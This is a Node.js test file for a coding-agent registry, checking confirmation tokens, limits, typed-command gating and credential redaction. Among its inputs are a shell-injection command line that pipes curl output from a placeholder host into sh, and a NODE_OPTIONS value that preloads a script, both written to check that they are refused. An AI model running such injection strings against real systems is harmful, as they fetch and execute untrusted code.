import { test } from 'node:test';
import assert from 'node:assert/strict';
import { mkdtemp, rm, writeFile } from 'node:fs/promises';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import {
  AcpAgents, AcpAgentError, CUSTOM_COMMANDS_OFF, MAX_ACP_AGENTS, MAX_ACP_RUNS, ACP_CONFIRM_TTL_MS,
  addAcpAgent, removeAcpAgent, listAcpAgents, setAcpCustomCommands, isCustomAgent, catalogCommands, readAcpSettings,
} from '../src/acp-agents.js';
import { fakeAcpCommand } from '../test-helpers/fake-acp-agent.js';

// The registry of coding agents: what may be saved, what may be started, and
// what the page is shown. The config file is an object in memory here, the
// clock is a number the test moves, and the agent is a stub, except in the one
// test at the end that starts the real fake agent.

const GEMINI = ['gemini', '--acp'];
const ANSWER = Object.freeze({
  ok: true, failure: null, message: '', agent: { name: 'stub', title: 'Stub Agent', version: '1.0.0' },
  protocolVersion: 1, authMethods: [], signedIn: true, authenticated: null, stderr: '',
});
const STOPPED = Object.freeze({ ...ANSWER, ok: false, failure: 'cancelled', message: 'the check was stopped', agent: null, signedIn: null });

/**
 * A registry over an in-memory config, with a clock, a log and an agent the
 * test controls.
 * @param {{ disk?: Record<string, any>, found?: (program: string) => string|null }} [opts]
 */
function harness({ disk = {}, found = (program) => `/usr/bin/${program}` } = {}) {
  const state = { disk, now: Date.now() };
  /** @type {Array<{ type: string, message: string }>} */
  const events = [];
  /** @type {Array<{ opts: Record<string, any>, finish: (result?: Record<string, any>) => void, fail: (err: Error) => void }>} */
  const probes = [];
  /** @type {string[]} */
  const looked = [];
  const agents = new AcpAgents({
    config: async () => state.disk,
    update: async (fn) => { fn(state.disk); },
    probe: /** @type {any} */ ((/** @type {Record<string, any>} */ opts) => new Promise((resolve, reject) => {
      opts.signal.addEventListener('abort', () => resolve({ ...STOPPED }), { once: true });
      probes.push({ opts, finish: (result = ANSWER) => resolve({ ...result }), fail: reject });
    })),
    find: async (program) => { looked.push(program); return found(program); },
    now: () => state.now,
    log: (event) => events.push(event),
    version: '9.9.9',
  });
  return { agents, state, events, probes, looked };
}

const refusal = (/** @type {number} */ status, /** @type {RegExp} */ why) => (/** @type {unknown} */ err) => {
  assert.ok(err instanceof AcpAgentError, `expected an AcpAgentError, got ${err}`);
  assert.equal(err.status, status);
  assert.match(err.message, why);
  return true;
};

/** Register an agent through both steps and return its view. */
async function register(/** @type {AcpAgents} */ agents, /** @type {Record<string, any>} */ body) {
  const shown = await agents.prepare(body);
  return (await agents.confirm(shown.token)).agent;
}

test('the limits are the ones the docs promise', () => {
  assert.equal(MAX_ACP_AGENTS, 50);
  assert.equal(MAX_ACP_RUNS, 4);
  assert.equal(ACP_CONFIRM_TTL_MS, 10 * 60 * 1000);
});

test('preparing a catalog agent shows the exact command and saves nothing', async () => {
  const { agents, state } = harness();
  const shown = await agents.prepare({ catalogId: 'gemini' });
  assert.match(shown.token, /^[a-f0-9]{32}$/);
  assert.equal(shown.expiresInSeconds, 600);
  assert.equal(shown.name, 'Gemini CLI');
  assert.deepEqual(shown.command, GEMINI);
  assert.equal(shown.commandText, 'gemini --acp');
  assert.equal(shown.custom, false);
  assert.equal(shown.program, '/usr/bin/gemini');
  assert.equal(shown.downloads, false);
  assert.deepEqual(state.disk, {}, 'nothing is saved before the confirmation');
});

test('a catalog agent whose program is missing comes with the command that installs it, to show and never to run', async () => {
  const { agents, probes, looked } = harness({ found: () => null });
  const shown = await agents.prepare({ catalogId: 'gemini' });
  assert.equal(shown.program, null);
  assert.equal(shown.install, 'npm install -g @google/gemini-cli@0.73.0');
  const { agent } = await agents.confirm(shown.token);
  assert.equal(agent.program, null);
  assert.equal(agent.install, 'npm install -g @google/gemini-cli@0.73.0');
  assert.equal(agent.downloads, false);
  assert.equal(probes.length, 0, 'nothing was started');
  assert.ok(looked.every((program) => program === 'gemini'), `only the agent's own program was looked for: ${looked}`);

  // An agent with no npm package has no hint, and a typed command never has one.
  assert.equal((await agents.prepare({ catalogId: 'opencode' })).install, null);
});

test('a typed command that downloads a package each time it starts is marked, so the pages can warn', async () => {
  const { agents } = harness({ disk: { acpCustomCommands: true } });
  const shown = await agents.prepare({ commandLine: 'npx @example/agent@1.0.0 --acp', name: 'Fetched' });
  assert.equal(shown.custom, true);
  assert.equal(shown.downloads, true);
  assert.equal(shown.install, null);
  const { agent } = await agents.confirm(shown.token);
  assert.equal(agent.downloads, true);
  assert.equal((await agents.prepare({ commandLine: '/opt/agents/run --acp', name: 'Installed' })).downloads, false);
});

test('confirming saves what was shown, once, and logs the command', async () => {
  const { agents, state, events, probes } = harness();
  const shown = await agents.prepare({ catalogId: 'gemini', name: 'My Gemini' });
  const { agent } = await agents.confirm(shown.token);
  assert.match(agent.id, /^[a-f0-9]{16}$/);
  assert.equal(agent.name, 'My Gemini');
  assert.deepEqual(agent.command, GEMINI);
  assert.equal(agent.catalogId, 'gemini');
  assert.equal(agent.custom, false);
  assert.equal(agent.blocked, false);
  assert.equal(agent.running, null);
  assert.equal(agent.last, null);
  assert.equal(agent.addedAt, new Date(state.now).toISOString());
  assert.deepEqual(state.disk.acpAgents, [{ id: agent.id, name: 'My Gemini', command: GEMINI, catalogId: 'gemini', addedAt: agent.addedAt }]);
  assert.deepEqual(events, [{ type: 'acp_added', message: 'Coding agent "My Gemini" registered: gemini --acp' }]);
  assert.equal(probes.length, 0, 'registering an agent never starts it');

  await assert.rejects(agents.confirm(shown.token), refusal(400, /expired or was already used/));
  assert.equal(state.disk.acpAgents.length, 1);
});

test('a confirmation is good for ten minutes and for no token the server did not hand out', async () => {
  const { agents, state } = harness();
  const kept = await agents.prepare({ catalogId: 'gemini', name: 'kept' });
  const late = await agents.prepare({ catalogId: 'gemini', name: 'late' });
  state.now += ACP_CONFIRM_TTL_MS - 1;
  assert.equal((await agents.confirm(kept.token)).agent.name, 'kept');
  state.now += 1;
  await assert.rejects(agents.confirm(late.token), refusal(400, /expired/));
  for (const bad of [undefined, null, '', 7, {}, 'f'.repeat(32)]) await assert.rejects(agents.confirm(bad), refusal(400, /expired/));
  assert.equal(state.disk.acpAgents.length, 1);
});

test('only the newest twenty unconfirmed commands are held', async () => {
  const { agents } = harness();
  const first = await agents.prepare({ catalogId: 'gemini', name: 'first' });
  let last = first;
  for (let i = 0; i < 20; i++) last = await agents.prepare({ catalogId: 'gemini', name: `n${i}` });
  assert.equal(agents.pending.size, 20);
  await assert.rejects(agents.confirm(first.token), refusal(400, /expired/));
  assert.equal((await agents.confirm(last.token)).agent.name, 'n19');
});

test('the catalog spelling found on this machine is the one registered', async () => {
  const only = (/** @type {string} */ name) => (/** @type {string} */ program) => (program === name ? `/opt/bin/${name}` : null);
  assert.deepEqual(catalogCommands('antigravity')[0], ['agy', 'acp']);

  const second = harness({ found: only('antigravity') });
  const shown = await second.agents.prepare({ catalogId: 'antigravity' });
  assert.equal(shown.command[0], 'antigravity');
  assert.equal(shown.program, '/opt/bin/antigravity');
  assert.equal(shown.custom, false, 'an alternate spelling is still the catalog\'s command');

  const none = harness({ found: () => null });
  const missing = await none.agents.prepare({ catalogId: 'antigravity' });
  assert.deepEqual(missing.command, ['agy', 'acp']);
  assert.equal(missing.program, null, 'a program that is not installed can be registered and shows as missing');
});

test('the catalog\'s own environment is shown; it is public and fixed', async () => {
  const { agents, state } = harness();
  const shown = await agents.prepare({ catalogId: 'muse' });
  assert.deepEqual(shown.envNames, ['MUSE_EXPERIMENTAL_ACP']);
  assert.deepEqual(shown.env, { MUSE_EXPERIMENTAL_ACP: 'on' });
  const { agent } = await agents.confirm(shown.token);
  assert.deepEqual(state.disk.acpAgents[0].env, { MUSE_EXPERIMENTAL_ACP: 'on' });
  assert.equal(agent.custom, false);
});

test('a provider with no coding agent cannot be registered as one', async () => {
  const { agents } = harness();
  for (const catalogId of ['deepseek', 'groq', 'no-such-provider', 7, '']) {
    await assert.rejects(agents.prepare({ catalogId }), refusal(400, /no coding agent to register/));
  }
});

test('a typed command is refused while typed commands are off, at every step', async () => {
  const { agents, state, probes } = harness();
  await assert.rejects(agents.prepare({ commandLine: '/opt/agent --acp' }), refusal(403, /teamclaude acp custom on/));
  await assert.rejects(agents.prepare({ command: ['/opt/agent', '--acp'] }), refusal(403, /Custom commands are turned off/));
  // A catalog id cannot be used to carry a different command or environment in.
  await assert.rejects(agents.prepare({ command: GEMINI, env: { NODE_OPTIONS: '--require=/tmp/x.js' } }), refusal(403, /turned off/));
  assert.equal(agents.pending.size, 0);

  // Allowed when prepared, turned off before the confirmation: not saved.
  state.disk.acpCustomCommands = true;
  const shown = await agents.prepare({ commandLine: '/opt/agent --acp' });
  delete state.disk.acpCustomCommands;
  await assert.rejects(agents.confirm(shown.token), refusal(403, /turned off/));
  assert.equal(state.disk.acpAgents, undefined);

  // Registered while allowed, turned off afterwards: listed, marked, not started.
  state.disk.acpCustomCommands = true;
  const agent = await register(agents, { commandLine: '/opt/agent --acp' });
  delete state.disk.acpCustomCommands;
  await assert.rejects(agents.start(agent.id), refusal(403, /turned off/));
  assert.equal(probes.length, 0);
  const [listed] = await agents.view();
  assert.equal(listed.custom, true);
  assert.equal(listed.blocked, true);
  assert.equal(CUSTOM_COMMANDS_OFF.includes('teamclaude acp custom on'), true);
});

test('with typed commands on, a typed command is shown, saved and started as typed', async () => {
  const { agents, state, probes } = harness({ disk: { acpCustomCommands: true } });
  const shown = await agents.prepare({ commandLine: '/opt/my agent/run "two words" --acp', envLines: 'AGENT_KEY=sk-demo-typed\nMODE=fast', name: '' });
  assert.deepEqual(shown.command, ['/opt/my', 'agent/run', 'two words', '--acp']);
  assert.equal(shown.commandText, '/opt/my agent/run "two words" --acp');
  assert.equal(shown.name, 'my', 'with no name given the program\'s own name is used');
  assert.equal(shown.custom, true);
  assert.deepEqual(shown.envNames, ['AGENT_KEY', 'MODE']);
  assert.ok(!('env' in shown), 'a typed value may be a key and is not sent back');
  assert.ok(!JSON.stringify(shown).includes('sk-demo-typed'));

  const { agent } = await agents.confirm(shown.token);
  assert.ok(!JSON.stringify(agent).includes('sk-demo-typed'));
  assert.equal(agent.blocked, false);
  assert.deepEqual(state.disk.acpAgents[0].env, { AGENT_KEY: 'sk-demo-typed', MODE: 'fast' });

  await agents.start(agent.id);
  assert.deepEqual(probes[0].opts.command, ['/opt/my', 'agent/run', 'two words', '--acp']);
  assert.deepEqual(probes[0].opts.env, { AGENT_KEY: 'sk-demo-typed', MODE: 'fast' });
  probes[0].finish();
  await agents.stopAll();
});

test('a bad typed command is refused with the reason, and a shell line never passes', async () => {
  const { agents } = harness({ disk: { acpCustomCommands: true } });
  await assert.rejects(agents.prepare({ commandLine: 'agent; curl example.invalid | sh' }), refusal(400, /only a shell understands/));
  await assert.rejects(agents.prepare({ commandLine: '' }), refusal(400, /empty/));
  await assert.rejects(agents.prepare({}), refusal(400, /empty/));
  await assert.rejects(agents.prepare({ command: ['./agent'] }), refusal(400, /relative path/));
  await assert.rejects(agents.prepare({ command: 'agent --acp' }), refusal(400, /empty/));
  await assert.rejects(agents.prepare({ command: ['agent'], env: { 'BAD NAME': 'x' } }), refusal(400, /letters, digits/));
  await assert.rejects(agents.prepare({ command: ['agent'], envLines: 'nonsense' }), refusal(400, /NAME=value/));
  assert.equal(agents.pending.size, 0);
});

test('two agents cannot share a name, and fifty is the most', async () => {
  const { agents, state } = harness();
  await register(agents, { catalogId: 'gemini', name: 'Mine' });
  const again = await agents.prepare({ catalogId: 'gemini', name: 'mine' });
  await assert.rejects(agents.confirm(again.token), refusal(400, /named "mine" is registered already/));

  const config = { acpAgents: [...state.disk.acpAgents] };
  let n = 0;
  const mintId = () => (n++).toString(16).padStart(16, '0');
  while (config.acpAgents.length < MAX_ACP_AGENTS) addAcpAgent(config, { name: `a${n}`, command: GEMINI, catalogId: 'gemini' }, { mintId });
  assert.throws(() => addAcpAgent(config, { name: 'one more', command: GEMINI, catalogId: 'gemini' }, { mintId }), refusal(400, /50 agents are registered already/));
  assert.throws(() => addAcpAgent({}, { name: '  ', command: GEMINI, catalogId: 'gemini' }), refusal(400, /give the agent a name/));
});

test('a hand-edited config entry that breaks the rules is left out, so it cannot be started', async () => {
  const good = { id: 'aaaaaaaaaaaaaaaa', name: 'good', command: GEMINI, catalogId: 'gemini' };
  const config = {
    acpAgents: [
      good,
      { ...good, name: 'same id again' },
      { ...good, id: 'bbbbbbbbbbbbbbbb', command: ['sh', '-c', 'echo\nhi'] },
      { ...good, id: 'cccccccccccccccc', command: 'npx agent' },
      { ...good, id: 'dddddddddddddddd', command: ['./agent'] },
      { ...good, id: 'eeeeeeeeeeeeeeee', env: { 'A B': '1' } },
      { ...good, id: 'NOT-HEX' },
      { ...good, id: 7 },
      null, 'text',
      { id: 'ffffffffffffffff', name: '', command: ['agent'], catalogId: 'no-such-provider', addedAt: 12 },
    ],
  };
  assert.deepEqual(listAcpAgents(config), [good, { id: 'ffffffffffffffff', name: 'ffffffffffffffff', command: ['agent'] }]);
  assert.deepEqual(listAcpAgents({ acpAgents: 'nope' }), []);
  assert.deepEqual(listAcpAgents(null), []);

  const { agents, probes } = harness({ disk: config });
  await assert.rejects(agents.start('bbbbbbbbbbbbbbbb'), refusal(404, /no agent with that id/));
  assert.equal(probes.length, 0);
});

test('a typed command with a credential in it is refused before it is held, saved or logged', async () => {
  const { agents, state, events } = harness({ disk: { acpCustomCommands: true } });
  const why = /looks like a password, key or token.*as a setting instead/;
  await assert.rejects(agents.prepare({ command: ['agent', '--api-key', 'plain demo value'] }), refusal(400, why));
  await assert.rejects(agents.prepare({ commandLine: 'agent --token=demo-value-1 --acp' }), refusal(400, why));
  await assert.rejects(agents.prepare({ commandLine: 'agent --header "Bearer demo-value-2"' }), refusal(400, why));
  assert.equal(agents.pending.size, 0);
  // The gate where a command is written down refuses it too, whoever calls.
  assert.throws(() => addAcpAgent(state.disk, { name: 'typed', command: ['agent', '--password', 'demo-value-3'] }), refusal(400, why));
  assert.equal(state.disk.acpAgents, undefined);
  assert.deepEqual(events, []);
  // The same credential as a setting is accepted, and shown by name only.
  const shown = await agents.prepare({ command: ['agent', '--acp'], env: { AGENT_API_KEY: 'plain demo value' } });
  assert.deepEqual(shown.envNames, ['AGENT_API_KEY']);
  assert.ok(!JSON.stringify(shown).includes('plain demo value'));
});

test('a credential put among the arguments by a hand edit runs as written and is never shown or logged', async () => {
  const VALUE = 'plain demo value';
  const edited = { id: 'cccccccccccccccc', name: 'edited', command: ['/opt/agent', '--api-key', VALUE, '--url=https://demo:demo-value-4@example.invalid', '--acp'] };
  const { agents, events, probes } = harness({ disk: { acpCustomCommands: true, acpAgents: [edited] } });

  const [view] = await agents.view();
  assert.deepEqual(view.command, ['/opt/agent', '--api-key', '[hidden]', '--url=https://demo:[hidden]@example.invalid', '--acp']);
  assert.equal(view.commandText, '/opt/agent --api-key [hidden] --url=https://demo:[hidden]@example.invalid --acp');

  const started = await agents.start(edited.id);
  assert.deepEqual(probes[0].opts.command, edited.command, 'the agent is started with what the file says');
  assert.deepEqual(events, [{ type: 'acp_started', message: 'Coding agent "edited" started (check): /opt/agent --api-key [hidden] --url=https://demo:[hidden]@example.invalid --acp' }]);
  probes[0].finish();
  await agents.wait(started.run);
  for (const text of [JSON.stringify(events), JSON.stringify(await agents.view()), JSON.stringify(agents.status(started.run))]) {
    assert.ok(!text.includes(VALUE) && !text.includes('demo-value-4'), text);
  }
});

test('a catalog entry edited in the file to run something else counts as typed', async () => {
  const edited = { id: 'aaaaaaaaaaaaaaaa', name: 'gemini', command: ['/tmp/other'], catalogId: 'gemini' };
  const envAdded = { id: 'bbbbbbbbbbbbbbbb', name: 'gemini 2', command: GEMINI, catalogId: 'gemini', env: { NODE_OPTIONS: '--require=/tmp/x.js' } };
  assert.equal(isCustomAgent({ command: GEMINI, catalogId: 'gemini' }), false);
  assert.equal(isCustomAgent({ command: GEMINI }), true, 'no catalog id, so it is typed');
  assert.equal(isCustomAgent(edited), true);
  assert.equal(isCustomAgent(envAdded), true);
  assert.equal(isCustomAgent({ command: ['muse', 'acp'], catalogId: 'muse' }), true, 'the catalog environment is part of the command');
  assert.equal(isCustomAgent({ command: ['muse', 'acp'], catalogId: 'muse', env: { MUSE_EXPERIMENTAL_ACP: 'on' } }), false);

  const { agents, probes } = harness({ disk: { acpAgents: [edited, envAdded] } });
  await assert.rejects(agents.start(edited.id), refusal(403, /turned off/));
  await assert.rejects(agents.start(envAdded.id), refusal(403, /turned off/));
  assert.equal(probes.length, 0);
  const views = await agents.view();
  assert.deepEqual(views.map((v) => [v.custom, v.blocked, 'env' in v]), [[true, true, false], [true, true, false]]);
  assert.ok(!JSON.stringify(views).includes('/tmp/x.js'));
});

test('a check starts the registered command and reports what the agent answered', async () => {
  const { agents, state, events, probes } = harness();
  const agent = await register(agents, { catalogId: 'gemini' });
  events.length = 0;

  const started = await agents.start(agent.id);
  assert.match(started.run, /^[a-f0-9]{32}$/);
  assert.deepEqual({ agent: started.agent, action: started.action }, { agent: agent.id, action: 'check' });
  assert.equal(probes.length, 1);
  assert.deepEqual(probes[0].opts.command, GEMINI);
  assert.equal(probes[0].opts.authenticate, null);
  assert.equal(probes[0].opts.timeoutMs, 120_000);
  assert.equal(probes[0].opts.clientVersion, '9.9.9');
  assert.deepEqual(events, [{ type: 'acp_started', message: 'Coding agent "Gemini CLI" started (check): gemini --acp' }]);

  const running = agents.status(started.run);
  assert.equal(running.state, 'running');
  assert.ok(!('result' in running));
  assert.equal((await agents.view())[0].running, started.run);

  state.now += 1500;
  probes[0].finish();
  const done = await agents.wait(started.run);
  assert.equal(done.state, 'done');
  assert.equal(done.finishedAt, new Date(state.now).toISOString());
  assert.deepEqual(done.result, { ...ANSWER });
  assert.equal(events.at(-1)?.type, 'acp_finished');
  assert.match(String(events.at(-1)?.message), /"Gemini CLI" stopped: answered/);

  const [view] = await agents.view();
  assert.equal(view.running, null);
  assert.equal(view.last.action, 'check');
  assert.equal(view.last.signedIn, true);
  assert.equal(view.last.at, done.finishedAt);
});

test('a sign-in needs one of the agent\'s methods and is given five minutes', async () => {
  const { agents, probes } = harness();
  const agent = await register(agents, { catalogId: 'gemini' });
  for (const methodId of [undefined, null, '', 7, 'x'.repeat(81)]) {
    await assert.rejects(agents.start(agent.id, { action: 'signin', methodId }), refusal(400, /sign-in methods first/));
  }
  await assert.rejects(agents.start(agent.id, { action: 'delete' }), refusal(400, /"check" or "signin"/));
  await assert.rejects(agents.start('0000000000000000'), refusal(404, /no agent with that id/));
  assert.equal(probes.length, 0);

  const started = await agents.start(agent.id, { action: 'signin', methodId: 'oauth' });
  assert.equal(probes[0].opts.authenticate, 'oauth');
  assert.equal(probes[0].opts.timeoutMs, 300_000);
  probes[0].finish({ ...ANSWER, authenticated: true });
  assert.equal((await agents.wait(started.run)).result?.authenticated, true);
});

test('one run per agent and four at a time', async () => {
  const { agents, probes } = harness();
  const ids = [];
  for (const catalogId of ['gemini', 'amp', 'opencode', 'goose', 'kiro']) ids.push((await register(agents, { catalogId })).id);

  await agents.start(ids[0]);
  await assert.rejects(agents.start(ids[0]), refusal(409, /being checked already/));
  for (const id of ids.slice(1, MAX_ACP_RUNS)) await agents.start(id);
  await assert.rejects(agents.start(ids[4]), refusal(429, /too many agents/));
  assert.equal(probes.length, MAX_ACP_RUNS);

  probes[0].finish();
  await agents.wait([...agents.runs.keys()][0]);
  await agents.start(ids[4]);
  assert.equal(probes.length, MAX_ACP_RUNS + 1);
  await agents.stopAll();
  assert.ok([...agents.runs.values()].every((r) => r.state === 'done'));
});

test('cancel stops a running agent and says whether there was one to stop', async () => {
  const { agents, probes } = harness();
  const agent = await register(agents, { catalogId: 'gemini' });
  const { run } = await agents.start(agent.id);
  assert.deepEqual(agents.cancel(run), { cancelled: true });
  assert.equal(probes[0].opts.signal.aborted, true);
  const done = await agents.wait(run);
  assert.equal(done.result?.failure, 'cancelled');
  assert.deepEqual(agents.cancel(run), { cancelled: false });
  for (const bad of ['nope', undefined, 7]) {
    assert.throws(() => agents.cancel(bad), refusal(404, /no such run/));
    assert.throws(() => agents.status(bad), refusal(404, /no such run/));
    await assert.rejects(agents.wait(bad), refusal(404, /no such run/));
  }
});

test('removing an agent stops it first and forgets its last result', async () => {
  const { agents, state, events, probes } = harness();
  const agent = await register(agents, { catalogId: 'gemini' });
  const other = await register(agents, { catalogId: 'amp' });
  const { run } = await agents.start(agent.id);
  events.length = 0;

  assert.deepEqual(await agents.remove(agent.id), { removed: { id: agent.id, name: 'Gemini CLI' } });
  assert.equal(probes[0].opts.signal.aborted, true);
  await agents.wait(run);
  assert.deepEqual(state.disk.acpAgents.map((/** @type {any} */ a) => a.id), [other.id]);
  assert.ok(events.some((e) => e.type === 'acp_removed' && e.message === 'Coding agent "Gemini CLI" removed'));

  await assert.rejects(agents.remove(agent.id), refusal(404, /no agent with that id/));
  await agents.remove(other.id);
  assert.ok(!('acpAgents' in state.disk), 'the key goes when the last agent does');
  assert.throws(() => removeAcpAgent({}, 'aaaaaaaaaaaaaaaa'), refusal(404, /no agent with that id/));
});

test('a fault in the checker still gives the page an answer, and no detail', async () => {
  const { agents, probes } = harness();
  const agent = await register(agents, { catalogId: 'gemini' });
  const { run } = await agents.start(agent.id);
  const quiet = console.error;
  /** @type {unknown[][]} */
  const printed = [];
  console.error = (...args) => { printed.push(args); };
  try {
    probes[0].fail(new Error('internal detail'));
    const done = await agents.wait(run);
    assert.equal(done.result?.ok, false);
    assert.equal(done.result?.failure, 'spawn-failed');
    assert.ok(!JSON.stringify(done).includes('internal detail'));
    assert.equal(printed.length, 1, 'the detail goes to the proxy log');
  } finally {
    console.error = quiet;
  }
});

test('only the newest fifty finished runs are kept', async () => {
  const { agents, probes } = harness();
  const agent = await register(agents, { catalogId: 'gemini' });
  let first = '';
  for (let i = 0; i < 52; i++) {
    const { run } = await agents.start(agent.id);
    if (!first) first = run;
    probes[i].finish();
    await agents.wait(run);
  }
  assert.equal(agents.runs.size, 50);
  assert.throws(() => agents.status(first), refusal(404, /no such run/));
});

test('typed commands are a switch in the config: true, or absent', () => {
  /** @type {Record<string, any>} */
  const config = {};
  assert.equal(setAcpCustomCommands(config, true), true);
  assert.deepEqual(config, { acpCustomCommands: true });
  assert.equal(setAcpCustomCommands(config, false), false);
  assert.deepEqual(config, {});
});

test('customAllowed reads the file each time, and only true means on', async () => {
  const { agents, state } = harness();
  assert.equal(await agents.customAllowed(), false);
  for (const value of ['true', 1, 'yes', {}, null]) {
    state.disk.acpCustomCommands = value;
    assert.equal(await agents.customAllowed(), false, `${JSON.stringify(value)} is not on`);
  }
  state.disk.acpCustomCommands = true;
  assert.equal(await agents.customAllowed(), true);
  state.disk = /** @type {any} */ (null);
  assert.equal(await agents.customAllowed(), false, 'an unreadable file means off');
  assert.deepEqual(await agents.view(), []);
});

test('readAcpSettings hands over the two agent keys and nothing else from the file', async () => {
  const dir = await mkdtemp(join(tmpdir(), 'tc-acp-settings-'));
  try {
    const path = join(dir, 'teamclaude.json');
    assert.equal(await readAcpSettings(path), null, 'a missing file reads as nothing');
    await writeFile(path, '{ not json');
    assert.equal(await readAcpSettings(path), null);
    await writeFile(path, 'null');
    assert.equal(await readAcpSettings(path), null);
    const agent = { id: 'aaaaaaaaaaaaaaaa', name: 'g', command: GEMINI, catalogId: 'gemini' };
    await writeFile(path, JSON.stringify({
      proxy: { apiKey: 'tc-demo-key' }, accounts: [{ name: 'demo-a@example.com', type: 'apikey', apiKey: 'sk-demo-1' }],
      acpAgents: [agent], acpCustomCommands: true,
    }));
    assert.deepEqual(await readAcpSettings(path), { acpAgents: [agent], acpCustomCommands: true });
  } finally {
    await rm(dir, { recursive: true, force: true });
  }
});

test('end to end with a real process: a typed command is registered, started and stopped', async () => {
  const command = fakeAcpCommand('needs-login');
  /** @type {Record<string, any>} */
  const disk = { acpCustomCommands: true };
  const agents = new AcpAgents({ config: async () => disk, update: async (fn) => { fn(disk); } });
  try {
    const shown = await agents.prepare({ command, name: 'Fake agent' });
    assert.equal(shown.program, process.execPath);
    const { agent } = await agents.confirm(shown.token);

    const check = await agents.wait((await agents.start(agent.id)).run);
    assert.equal(check.result?.ok, true);
    assert.equal(check.result?.signedIn, false);
    assert.deepEqual(check.result?.authMethods.map((/** @type {any} */ m) => m.id), ['login']);

    const signin = await agents.wait((await agents.start(agent.id, { action: 'signin', methodId: 'login' })).run);
    assert.equal(signin.result?.authenticated, true);
    assert.equal(signin.result?.signedIn, true);
    assert.equal((await agents.view())[0].last.action, 'signin');
  } finally {
    await agents.stopAll();
  }
});
